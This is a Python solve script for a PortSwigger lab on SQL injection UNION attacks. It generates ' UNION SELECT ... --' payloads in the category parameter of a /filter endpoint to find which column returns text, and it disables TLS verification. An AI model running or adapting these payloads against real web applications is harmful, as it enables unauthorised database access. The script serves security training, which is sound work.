#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection UNION attack, finding a column containing text.
Finds which column accepts text and injects a provided value into it.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def get_target_value(lab_host: str) -> str:
    resp = requests.get(f"https://{lab_host}/", verify=False)
    match = re.search(r"Make the database retrieve the string: '([^']+)'", resp.text)
    return match.group(1) if match else None


def find_text_column(lab_host: str, num_cols: int, marker: str) -> int:
    for i in range(num_cols):
        parts = ["NULL"] * num_cols
        parts[i] = f"'{marker}'"
        payload = f"' UNION SELECT {','.join(parts)}--"
        resp = requests.get(f"https://{lab_host}/filter", params={"category": payload}, verify=False)
        if marker in resp.text:
            return i
    return -1


def main():
    parser = argparse.ArgumentParser(description="SQLi UNION attack — find text column and inject value")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("--cols", type=int, default=3, help="Number of columns (default: 3)")
    parser.add_argument("--value", help="Value to inject (auto-detected from page if omitted)")
    args = parser.parse_args()

    value = args.value or get_target_value(args.lab_host)
    print(f"[*] Target value: {value}")

    col = find_text_column(args.lab_host, args.cols, value)
    if col >= 0:
        print(f"[+] Text column: {col + 1} (0-indexed: {col}) — lab solved.")
    else:
        print("[-] Text column not found.")


if __name__ == "__main__":
    main()
